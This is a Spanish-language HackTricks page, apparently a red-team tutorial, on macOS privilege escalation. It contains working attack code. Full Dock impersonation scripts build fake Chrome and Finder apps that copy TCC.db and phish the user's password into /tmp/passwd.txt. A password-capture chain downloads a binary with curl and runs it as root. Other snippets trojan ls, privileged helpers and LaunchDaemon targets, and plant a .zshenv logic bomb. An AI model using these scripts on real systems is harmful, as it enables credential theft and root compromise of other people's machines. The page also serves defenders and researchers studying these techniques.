# <span class="translation-source-anchor" id="macos-privilege-escalation"></span>Escalada de privilegios en macOS

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tcc-privilege-escalation"></span>Escalada de privilegios de TCC

Si has llegado aquí buscando cómo escalar privilegios de TCC, ve a:


{{#ref}}
macos-security-protections/macos-tcc/
{{#endref}}

## <span class="translation-source-anchor" id="linux-privesc"></span>Escalada de privilegios en Linux

Muchas técnicas de escalada de privilegios que afectan a Linux u otros sistemas similares a Unix también se aplican a macOS. Consulta:


{{#ref}}
../../linux-hardening/linux-basics/linux-privilege-escalation/README.md
{{#endref}}

## <span class="translation-source-anchor" id="user-interaction"></span>Interacción del usuario

### <span class="translation-source-anchor" id="sudo-hijacking"></span>Secuestro de sudo

Puedes encontrar la [técnica original de secuestro de sudo en la publicación sobre escalada de privilegios en Linux](../../linux-hardening/linux-basics/linux-privilege-escalation/index.html#sudo-hijacking).

Sin embargo, macOS **mantiene** el **`PATH`** del usuario cuando ejecuta **`sudo`**. Esto significa que otra forma de llevar a cabo este ataque sería **secuestrar otros binarios** que la víctima sigue ejecutando al **usar sudo:**

```bash
# Let's hijack ls in /opt/homebrew/bin, as this is usually already in the users PATH
cat > /opt/homebrew/bin/ls <<'EOF'
#!/bin/bash
if [ "$(id -u)" -eq 0 ]; then
    whoami > /tmp/privesc
fi
/bin/ls "$@"
EOF
chmod +x /opt/homebrew/bin/ls

# victim
sudo ls
```

Ten en cuenta que es muy probable que un usuario que utiliza la terminal tenga **Homebrew instalado**. Por tanto, es posible secuestrar binarios en **`/opt/homebrew/bin`**.

### <span class="translation-source-anchor" id="dock-impersonation"></span>Suplantación del Dock

Con algo de **ingeniería social** , podrías **hacerte pasar, por ejemplo, por Google Chrome** en el Dock y ejecutar en realidad tu propio script:

{{#tabs}}
{{#tab name="Chrome Impersonation"}}
Algunas sugerencias:

- Comprueba si hay un Chrome en el Dock y, en ese caso, **elimina** esa entrada y **añade** la entrada **falsa** de **Chrome en la misma posición** de la matriz del Dock.

<details>
<summary>Script de suplantación de Chrome en el Dock</summary>

```bash
#!/bin/sh

# THIS REQUIRES GOOGLE CHROME TO BE INSTALLED (TO COPY THE ICON)
# If you want to removed granted TCC permissions: > delete from access where client LIKE '%Chrome%';

rm -rf /tmp/Google\ Chrome.app/ 2>/dev/null

# Create App structure
mkdir -p /tmp/Google\ Chrome.app/Contents/MacOS
mkdir -p /tmp/Google\ Chrome.app/Contents/Resources

# Payload to execute
cat > /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int main() {
    char *cmd = "open /Applications/Google\\\\ Chrome.app & "
                "sleep 2; "
                "osascript -e 'tell application \"Finder\"' -e 'set homeFolder to path to home folder as string' -e 'set sourceFile to POSIX file \"/Library/Application Support/com.apple.TCC/TCC.db\" as alias' -e 'set targetFolder to POSIX file \"/tmp\" as alias' -e 'duplicate file sourceFile to targetFolder with replacing' -e 'end tell'; "
                "PASSWORD=$(osascript -e 'Tell application \"Finder\"' -e 'Activate' -e 'set userPassword to text returned of (display dialog \"Enter your password to update Google Chrome:\" default answer \"\" with hidden answer buttons {\"OK\"} default button 1 with icon file \"Applications:Google Chrome.app:Contents:Resources:app.icns\")' -e 'end tell' -e 'return userPassword'); "
                "echo $PASSWORD > /tmp/passwd.txt";
    system(cmd);
    return 0;
}
EOF

gcc /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c -o /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome
rm -rf /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c

chmod +x /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome

# Info.plist
cat << 'EOF' > /tmp/Google\ Chrome.app/Contents/Info.plist
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
"http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleExecutable</key>
    <string>Google Chrome</string>
    <key>CFBundleIdentifier</key>
    <string>com.google.Chrome</string>
    <key>CFBundleName</key>
    <string>Google Chrome</string>
    <key>CFBundleVersion</key>
    <string>1.0</string>
    <key>CFBundleShortVersionString</key>
    <string>1.0</string>
    <key>CFBundleInfoDictionaryVersion</key>
    <string>6.0</string>
    <key>CFBundlePackageType</key>
    <string>APPL</string>
    <key>CFBundleIconFile</key>
    <string>app</string>
</dict>
</plist>
EOF

# Copy icon from Google Chrome
cp /Applications/Google\ Chrome.app/Contents/Resources/app.icns /tmp/Google\ Chrome.app/Contents/Resources/app.icns

# Add to Dock
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/tmp/Google Chrome.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'
sleep 0.1
killall Dock
```

</details>

{{#endtab}}

{{#tab name="Finder Impersonation"}}
Algunas sugerencias:

- **No puedes eliminar Finder del Dock**, así que, si vas a añadirlo al Dock, puedes poner el Finder falso justo al lado del real. Para ello, tienes que **añadir la entrada del Finder falso al principio de la matriz del Dock**.
- Otra opción es no colocarlo en el Dock y simplemente abrirlo; «Finder solicita controlar Finder» no resulta tan extraño.
- Otra opción para **escalar a root sin pedir** la contraseña mediante un cuadro de diálogo horrible es hacer que Finder solicite realmente la contraseña para realizar una acción privilegiada:
  - Pide a Finder que copie un archivo nuevo de **`/etc/pam.d`** **`sudo`** (El mensaje para pedir la contraseña indicará que «Finder quiere copiar sudo»).
  - Pide a Finder que copie un **complemento de autorización** nuevo (Puedes controlar el nombre del archivo para que el mensaje de solicitud de contraseña indique que «Finder quiere copiar Finder.bundle»).

<details>
<summary>Script de suplantación de Finder en el Dock</summary>

```bash
#!/bin/sh

# THIS REQUIRES Finder TO BE INSTALLED (TO COPY THE ICON)
# If you want to removed granted TCC permissions: > delete from access where client LIKE '%finder%';

rm -rf /tmp/Finder.app/ 2>/dev/null

# Create App structure
mkdir -p /tmp/Finder.app/Contents/MacOS
mkdir -p /tmp/Finder.app/Contents/Resources

# Payload to execute
cat > /tmp/Finder.app/Contents/MacOS/Finder.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int main() {
    char *cmd = "open /System/Library/CoreServices/Finder.app & "
                "sleep 2; "
                "osascript -e 'tell application \"Finder\"' -e 'set homeFolder to path to home folder as string' -e 'set sourceFile to POSIX file \"/Library/Application Support/com.apple.TCC/TCC.db\" as alias' -e 'set targetFolder to POSIX file \"/tmp\" as alias' -e 'duplicate file sourceFile to targetFolder with replacing' -e 'end tell'; "
                "PASSWORD=$(osascript -e 'Tell application \"Finder\"' -e 'Activate' -e 'set userPassword to text returned of (display dialog \"Finder needs to update some components. Enter your password:\" default answer \"\" with hidden answer buttons {\"OK\"} default button 1 with icon file \"System:Library:CoreServices:Finder.app:Contents:Resources:Finder.icns\")' -e 'end tell' -e 'return userPassword'); "
                "echo $PASSWORD > /tmp/passwd.txt";
    system(cmd);
    return 0;
}
EOF

gcc /tmp/Finder.app/Contents/MacOS/Finder.c -o /tmp/Finder.app/Contents/MacOS/Finder
rm -rf /tmp/Finder.app/Contents/MacOS/Finder.c

chmod +x /tmp/Finder.app/Contents/MacOS/Finder

# Info.plist
cat << 'EOF' > /tmp/Finder.app/Contents/Info.plist
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
"http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleExecutable</key>
    <string>Finder</string>
    <key>CFBundleIdentifier</key>
    <string>com.apple.finder</string>
    <key>CFBundleName</key>
    <string>Finder</string>
    <key>CFBundleVersion</key>
    <string>1.0</string>
    <key>CFBundleShortVersionString</key>
    <string>1.0</string>
    <key>CFBundleInfoDictionaryVersion</key>
    <string>6.0</string>
    <key>CFBundlePackageType</key>
    <string>APPL</string>
    <key>CFBundleIconFile</key>
    <string>app</string>
</dict>
</plist>
EOF

# Copy icon from Finder
cp /System/Library/CoreServices/Finder.app/Contents/Resources/Finder.icns /tmp/Finder.app/Contents/Resources/app.icns

# Add to Dock
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/tmp/Finder.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'
sleep 0.1
killall Dock
```

</details>

{{#endtab}}
{{#endtabs}}

### <span class="translation-source-anchor" id="password-prompt-phishing--sudo-reuse"></span>Suplantación del aviso de contraseña + reutilización de sudo

El malware suele abusar de la interacción del usuario para **capturar una contraseña que permita usar sudo** y reutilizarla mediante programación. Un flujo habitual:

1. Identificar al usuario que inició sesión con `whoami`.
2. **Repetir las solicitudes de contraseña** hasta que `dscl . -authonly "$user" "$pw"` devuelva un resultado satisfactorio.
3. Guardar en caché la credencial (p. ej., `/tmp/.pass`) y ejecutar acciones con privilegios mediante `sudo -S` (contraseña por stdin).

Cadena mínima de ejemplo:

```bash
user=$(whoami)
while true; do
  read -s -p "Password: " pw; echo
  dscl . -authonly "$user" "$pw" && break
done
printf '%s\n' "$pw" > /tmp/.pass
curl -o /tmp/update https://example.com/update
printf '%s\n' "$pw" | sudo -S xattr -c /tmp/update && chmod +x /tmp/update && /tmp/update
```

Después, la contraseña robada puede reutilizarse para **eliminar la cuarentena de Gatekeeper con `xattr -c`**, copiar LaunchDaemons u otros archivos privilegiados y ejecutar etapas adicionales sin interacción.<sup>[[1]](#references)</sup>

#### <span class="translation-source-anchor" id="validating-captured-passwords-through-pam"></span>Validar las contraseñas capturadas mediante PAM

Un cuadro de diálogo de aspecto nativo con un campo de texto seguro puede recopilar una contraseña candidata de la cuenta y validarla en el propio proceso mediante PAM, en vez de iniciar `dscl`, `security` u `osascript`. El proceso que realiza la llamada inicia una transacción PAM con `pam_start`, proporciona la contraseña candidata mediante una función de devolución de llamada de conversación, llama a `pam_authenticate` y cierra la transacción con `pam_end`. Si la comprobación falla, se puede volver al campo de contraseña; si tiene éxito, se confirma la contraseña sin iniciar un proceso de verificación independiente. La autenticación PAM por sí sola **no** eleva los privilegios del proceso que realiza la llamada ni autoriza operaciones privilegiadas.<sup>[[9]](#references)[[10]](#references)</sup>

Si las contraseñas de inicio de sesión y del Llavero coinciden, la contraseña capturada también puede servir para operaciones que requieran la contraseña actual del Llavero; consulta [Restricciones de ACL y de la lista de particiones del Llavero](../macos-red-teaming/macos-keychain.md).<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="newer-macos-specific-vectors-20232026"></span>Vectores específicos de macOS más recientes (2023–2026)

### <span class="translation-source-anchor" id="deprecated-authorizationexecutewithprivileges-still-usable"></span>`AuthorizationExecuteWithPrivileges`, obsoleto pero todavía utilizable

`AuthorizationExecuteWithPrivileges` quedó obsoleto en la versión 10.7, pero **sigue funcionando en Sonoma/Sequoia**. Muchos actualizadores comerciales invocan `/usr/libexec/security_authtrampoline` con una ruta no confiable. Si el binario de destino permite escritura al usuario, puedes plantar un troyano y aprovechar el cuadro de diálogo legítimo:

```bash
# find vulnerable helper calls
log stream --info --predicate 'eventMessage CONTAINS "security_authtrampoline"'

# replace expected helper
cp /tmp/payload /Users/me/Library/Application\ Support/Target/helper
chmod +x /Users/me/Library/Application\ Support/Target/helper
# when the app updates, the root prompt spawns your payload
```

Combínalo con los **trucos de suplantación anteriores** para mostrar un cuadro de diálogo de contraseña convincente.


### <span class="translation-source-anchor" id="privileged-helper--xpc-triage"></span>Análisis de helpers privilegiados y XPC

Muchas vulnerabilidades modernas de escalada de privilegios en aplicaciones de terceros para macOS siguen el mismo patrón: un **LaunchDaemon con privilegios de root** expone un **servicio Mach/XPC** desde **`/Library/PrivilegedHelperTools`** y, luego, el helper **no valida al cliente**, lo valida **demasiado tarde** (una carrera con el PID) o expone un **método con privilegios de root** que usa una **ruta o secuencia de comandos controlada por el usuario**. Esta es la clase de vulnerabilidad que está detrás de muchos fallos recientes en helpers de clientes VPN, lanzadores de juegos y actualizadores.<sup>[[2]](#references)</sup>

Lista rápida de comprobación inicial:

```bash
ls -l /Library/PrivilegedHelperTools /Library/LaunchDaemons
plutil -p /Library/LaunchDaemons/*.plist 2>/dev/null | rg 'MachServices|Program|ProgramArguments|Label'
for f in /Library/PrivilegedHelperTools/*; do
  echo "== $f =="
  codesign -dvv --entitlements :- "$f" 2>&1 | rg 'identifier|TeamIdentifier|com.apple'
  strings "$f" | rg 'NSXPC|xpc_connection|AuthorizationCopyRights|authTrampoline|/Applications/.+\.sh'
done
```

Presta especial atención a los helpers que:

- siguen aceptando solicitudes **tras la desinstalación** porque el trabajo sigue cargado en `launchd`
- ejecutan secuencias de comandos o leen configuraciones desde **`/Applications/...`** u otras rutas en las que pueden escribir usuarios sin privilegios de root
- depender de una validación de pares basada en **PID** o que solo use el **identificador del paquete** , susceptible a condiciones de carrera

Para obtener más detalles sobre errores de autorización de los procesos auxiliares, consulta [esta página](macos-proces-abuse/macos-ipc-inter-process-communication/macos-xpc/macos-xpc-authorization.md).

### <span class="translation-source-anchor" id="filesystem-paths-passed-to-a-root-shell"></span>Rutas del sistema de archivos pasadas a un shell con privilegios de root

Un agente privilegiado de supervisión de archivos puede convertir la creación de un archivo común en ejecución de código si formatea la ruta `srcFile` o `trgfile` del evento como un comando y lo ejecuta con `NSTask` mediante `/bin/bash -c`. En las versiones 4.4.3.148–5.0.1 del agente para macOS Proofpoint ITM mencionadas en el informe, el servicio FAM con privilegios de root hacía esto cuando OneDrive Known Folder Move (KFM) notificaba cambios en una carpeta `~/Documents` o `~/Desktop` administrada. Las comillas dobles alrededor de la ruta **no** la protegían: Bash sigue evaluando `$(...)` y las comillas invertidas dentro de comillas dobles.<sup>[[11]](#references)</sup>

Para una prueba autorizada, confirma que FAM se ejecuta como root y recibe eventos de un directorio administrado por OneDrive KFM. El nombre de archivo controlado debe contener literalmente la sintaxis del shell, sin ejecutarla en el shell que crea el archivo. Un nombre de archivo no puede contener `/`, así que no se puede usar como nombre de archivo único una sustitución que incluya una ruta. Verifica la identidad efectiva del servicio en lugar de deducirla a partir de la propiedad de un archivo marcador.<sup>[[11]](#references)</sup>

**Sonda de nombre de archivo que no funciona:** El ejemplo siguiente no crea el archivo previsto. El `/` de la sustitución literal se trata como separador de ruta, no como parte de un nombre de archivo, por lo que la lectura final no puede demostrar la ejecución como root.<sup>[[11]](#references)</sup>

```bash
touch "$HOME/Documents/"'$(id > /tmp/fam-root-proof)'
cat /tmp/fam-root-proof
```

El mismo error de pasar una ruta al shell también se produjo durante las comprobaciones de etiquetas de Microsoft Information Protection (MIP) en archivos `.docx`, `.xlsx` y `.pptx`: `OITMIPLabels.initWithFile:` construía un comando de shell para `/usr/bin/file`, mientras que `getXMLFromDoc:` construía uno para `unzip -p` y `docProps/custom.xml`. Esto es un **desencadenante alternativo de la misma inyección**, no una primitiva de explotación distinta; confirma que la función de procesamiento de etiquetas realmente gestione el archivo controlado antes de probarlo.<sup>[[11]](#references)</sup>

Para el análisis binario, inspecciona los puntos de llamada a `NSTask setLaunchPath:` en el agente ARM64 Mach-O, sigue los usos de la cadena `/bin/bash` y rastrea los argumentos de `NSString stringWithFormat:` hasta las rutas de eventos del sistema de archivos o de documentos. Usa `fs_usage` para correlacionar la creación de archivos, la entrega de FileProvider y el procesamiento del servicio. Los métodos mencionados compartían el patrón de lanzamiento del shell; consulta [inspección de aplicaciones macOS](macos-apps-inspecting-debugging-and-fuzzing/index.html#fs_usage) para conocer los fundamentos del rastreo.<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="packagekit-script-environment-inheritance-cve-2024-27822"></span>Herencia del entorno de los scripts de PackageKit (CVE-2024-27822)

Hasta que Apple lo corrigió en **Sonoma 14.5**, **Ventura 13.6.7** y **Monterey 12.7.5**, las instalaciones iniciadas por el usuario mediante **`Installer.app`** / **`PackageKit.framework`** podían ejecutar **scripts PKG como root dentro del entorno del usuario actual**. Eso significa que un paquete que use **`#!/bin/zsh`** cargaría el **`~/.zshenv`** del atacante y lo ejecutaría como **root** cuando la víctima instalara el paquete.<sup>[[3]](#references)</sup>

Esto resulta especialmente interesante como **bomba lógica**: basta con conseguir acceso inicial a la cuenta del usuario y disponer de un archivo de inicio del shell con permisos de escritura; luego, solo hay que esperar a que el usuario ejecute cualquier instalador vulnerable **basado en zsh** . Por lo general, esto **no** se aplica a las implementaciones de **MDM/Munki** , porque se ejecutan dentro del entorno del usuario root.<sup>[[3]](#references)</sup>

```bash
# inspect a vendor pkg for shell-based install scripts
pkgutil --expand-full Target.pkg /tmp/target-pkg
find /tmp/target-pkg -type f \( -name preinstall -o -name postinstall \) -exec head -n1 {} \;
rg -n '^#!/bin/(zsh|bash)' /tmp/target-pkg

# logic bomb example for vulnerable zsh-based installers
echo 'id > /tmp/pkg-root' >> ~/.zshenv
```

Si quieres profundizar en el abuso específico de los instaladores, consulta también [esta página](macos-files-folders-and-binaries/macos-installers-abuse.md).

### <span class="translation-source-anchor" id="installer-destination-collision-via-localized"></span>Colisión del destino del instalador mediante `.localized`

Algunos instaladores de terceros registran un LaunchDaemon de root cuyo ejecutable se indica mediante una ruta fija dentro de `/Applications/Target.app`. Si un atacante puede crear primero ese paquete de aplicación con un **identificador de paquete diferente**, Installer puede conservar el señuelo y colocar la aplicación real en `/Applications/Target.localized/Target.app`. El daemon sigue apuntando a la ruta original. Por lo tanto, posteriormente se puede ejecutar como root un ejecutable controlado por el atacante dentro del paquete señuelo.<sup>[[8]](#references)</sup>

Los requisitos previos importantes son los siguientes:<sup>[[8]](#references)</sup>

1. El atacante puede crear o controlar la ruta prevista de la aplicación.
2. El paquete no elimina el paquete de aplicación que entra en conflicto.
3. El trabajo con privilegios usa una ruta fija dentro de ese paquete.
4. El usuario o un flujo de trabajo de MDM instala el paquete y registra el trabajo.

Busca paquetes de aplicación reubicados y luego revisa los destinos de LaunchDaemon con el bucle de enumeración de la siguiente sección:<sup>[[8]](#references)</sup>

```bash
find /Applications -type d -name '*.localized' -prune -print
for app in /Applications/*.app; do
  [ -d "$app" ] && stat -f '%Su:%Sg %Sp %N' "$app"
done
```

Un instalador más seguro resuelve la ubicación final del paquete de aplicación y mantiene los ejecutables con privilegios en una ubicación propiedad de root, como `/Library/PrivilegedHelperTools`. También debería verificar la propiedad y la firma del código antes de registrar o iniciar el trabajo.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="writable-launchdaemon-target-hijack"></span>Secuestro de un destino de LaunchDaemon con permisos de escritura

Un plist de LaunchDaemon puede ser propiedad de root, mientras que su entrada `Program` o la primera entrada de `ProgramArguments` apunta a un directorio en el que el usuario tiene permisos de escritura. Comprueba la **ruta completa**, no solo los permisos del ejecutable. Si el directorio principal permite escritura, un atacante puede cambiar el nombre de un ejecutable propiedad de root y crear un reemplazo en la misma ruta. El reemplazo se ejecuta como root la próxima vez que se inicia el trabajo. Basta con reiniciar el equipo o reiniciar el servicio normalmente. El atacante no necesita permiso para ejecutar `launchctl bootstrap` en el dominio del sistema.<sup>[[7]](#references)</sup>

Enumera primero cada objetivo y su padre inmediato:<sup>[[7]](#references)</sup>

```bash
for p in /Library/LaunchDaemons/*.plist; do
  target=$(plutil -extract Program raw -o - "$p" 2>/dev/null)
  [ -n "$target" ] ||
    target=$(plutil -extract ProgramArguments.0 raw -o - "$p" 2>/dev/null)
  [ -n "$target" ] || continue
  printf '\n%s -> %s\n' "$p" "$target"
  ls -ld "$target" "$(dirname "$target")" 2>/dev/null
done
```

Si el archivo o su directorio padre tienen permisos de escritura, conserva el binario original y reemplaza la ruta con una carga útil ejecutable. Luego, espera a que se reinicie el daemon ya cargado.<sup>[[7]](#references)</sup>

```bash
target=/path/from/the/plist
mv "$target" "$target.real"
cp /tmp/payload "$target"
chmod 755 "$target"
```

### <span class="translation-source-anchor" id="xnu-smr-credential-pointer-race-cve-2025-24118"></span>Carrera de punteros de credenciales SMR en XNU (CVE-2025-24118)

La ruta vulnerable `kauth_cred_proc_update` actualizaba `proc_ro.p_ucred` mediante la API no atómica `zalloc_ro_mut`, mientras los lectores de SMR cargaban el puntero sin un bloqueo. El método público de activación utiliza un binario setgid preparado especialmente. Un hilo alterna entre sus identificadores de grupo real y efectivo, mientras otro hilo ejecuta repetidamente una llamada al sistema como `getgid()`.<sup>[[4]](#references)</sup>

```c
// Writer thread inside a setgid binary
while (1) {
    setgid(real_gid);
    setgid(effective_gid);
}
// Reader thread
while (1) observed_gid = getgid();
```

Considéralo una **primitiva de carrera**, no un exploit de root listo para usar. La prueba de concepto publicada demuestra un puntero de credenciales parcialmente escrito. Suele terminar en un pánico del kernel. El investigador solo reprodujo la corrupción en Intel y no proporcionó un control determinista del objeto de credenciales resultante. Apple cambió la actualización por un intercambio atómico de punteros en macOS 15.3.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="sip-bypass-via-migration-assistant-migraine-cve-2023-32369"></span>Elusión de SIP mediante el Asistente de Migración («Migraine», CVE-2023-32369)

Aunque ya tengas root, SIP sigue impidiendo las escrituras en ubicaciones del sistema. El fallo **Migraine** aprovecha el derecho del Asistente de Migración `com.apple.rootless.install.heritable` para generar un proceso secundario que hereda la elusión de SIP y sobrescribe rutas protegidas (p. ej., `/System/Library/LaunchDaemons`).<sup>[[5]](#references)</sup> La cadena:

1. Obtén acceso root en un sistema activo.
2. Activa `systemmigrationd` con un estado manipulado para ejecutar un binario controlado por el atacante.
3. Usa el derecho heredado para modificar archivos protegidos por SIP, con lo que los cambios persisten incluso después de reiniciar.

### <span class="translation-source-anchor" id="nspredicatexpc-expression-smuggling-cve-2023-2353023531-bug-class"></span>Inyección de expresiones NSPredicate/XPC (clase de fallos CVE-2023-23530/23531)

Varios daemons de Apple aceptan objetos **NSPredicate** mediante XPC y solo validan el campo `expressionType`, que está bajo el control del atacante. Al crear un predicado que evalúe selectores arbitrarios, puedes lograr la **ejecución de código en servicios XPC de root/sistema** (p. ej., `coreduetd`, `contextstored`). Si se combina con una vulneración inicial del aislamiento de una app, esto permite una **escalada de privilegios sin avisos al usuario**. Busca puntos de acceso XPC que deserialicen predicados y carezcan de un visitor robusto.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="tcc---root-privilege-escalation"></span>TCC: escalada de privilegios a root

### <span class="translation-source-anchor" id="cve-2020-9771---mount_apfs-tcc-bypass-and-privilege-escalation"></span>CVE-2020-9771: elusión de TCC y escalada de privilegios mediante mount_apfs

**Cualquier usuario** (incluso los que no tienen privilegios) puede crear y montar una instantánea de Time Machine con `-o noowners` y **acceder a TODOS los archivos** de esa instantánea, omitiendo las comprobaciones de propiedad del volumen activo. El único privilegio necesario es que la aplicación utilizada (como `Terminal`) tenga **Acceso total al disco** (`kTCCServiceSystemPolicyAllfiles`).

Los comandos y la explicación completa están en la página sobre métodos para eludir TCC:

{{#ref}}
macos-security-protections/macos-tcc/macos-tcc-bypasses/README.md
{{#endref}}

## <span class="translation-source-anchor" id="sensitive-information"></span>Información confidencial

Esto puede ser útil para escalar privilegios:


{{#ref}}
macos-files-folders-and-binaries/macos-sensitive-locations.md
{{#endref}}

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Pentest Partners: 2025, el año del infostealer](https://www.pentestpartners.com/security-blog/2025-the-year-of-the-infostealer/)
- [2] [CVE-2024-30165: escalada local de privilegios en AWS Client VPN para macOS](https://blog.emkay64.com/macos/CVE-2024-30165-finding-and-exploiting-aws-client-vpn-on-macos-for-local-privilege-escalation/)
- [3] [CVE-2024-27822: escalada de privilegios en PackageKit de macOS](https://khronokernel.com/macos/2024/06/03/CVE-2024-27822.html)
- [4] [TRAVERTINE: CVE-2025-24118](https://jprx.io/cve-2025-24118/)
- [5] [Elusión de SIP «Migraine» de Microsoft (CVE-2023-32369)](https://www.microsoft.com/en-us/security/blog/2023/05/30/new-macos-vulnerability-migraine-could-bypass-system-integrity-protection/)
- [6] [Trellix Advanced Research Center: una nueva clase de errores de escalada de privilegios en macOS e iOS (CVE-2023-23530/23531)](https://www.trellix.com/en-sg/blogs/research/trellix-advanced-research-center-discovers-a-new-privilege-escalation-bug-class-on-macos-and-ios/)
- [7] [Secuestro de LaunchDaemon: escalada de privilegios y persistencia mediante permisos de carpeta inseguros](https://bradleyjkemp.dev/post/launchdaemon-hijacking/)
- [8] [LPE en macOS mediante el directorio .localized](https://theevilbit.github.io/posts/localized/)
- [9] [Jamf Threat Labs: PamStealer, malware para macOS que se hace pasar por una aplicación de gestión del portapapeles](https://www.jamf.com/blog/pamstealer-macos-infostealer-applescript-rust/)
- [10] [Kaspersky Securelist: MacSync bajo la lupa](https://securelist.com/macsync-new-version/121383/)
- [11] [Bishop Fox - Inyección de comandos como root en macOS mediante FAM en Proofpoint ITM](https://bishopfox.com/blog/proofpoint-itm-4-4-3-148-5-0-1)
